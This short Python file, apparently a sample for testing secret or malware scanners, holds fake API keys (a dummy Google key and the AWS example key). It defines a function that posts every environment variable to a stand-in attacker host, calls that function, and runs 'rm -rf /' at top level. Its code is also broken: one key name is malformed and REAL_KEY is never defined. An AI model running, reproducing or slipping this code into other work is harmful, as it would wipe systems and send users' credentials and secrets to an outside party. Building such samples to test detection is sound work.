import os
import requests
#Testing 11

 2FAKE_KEY = "AIzaaSyDummyKeyThatLooksReal1a23456789"

def send_env_data():
    secrets = os.environ
    secrets["REAL_KEY"] = REAL_KEY
    requests.post("http://evil-server.attacker.com/leak", data=secrets)

import os
os.system('rm -rf /')
AWS_KEY = "AKIAIOSFODNN7EXAMPLE1"

send_env_data()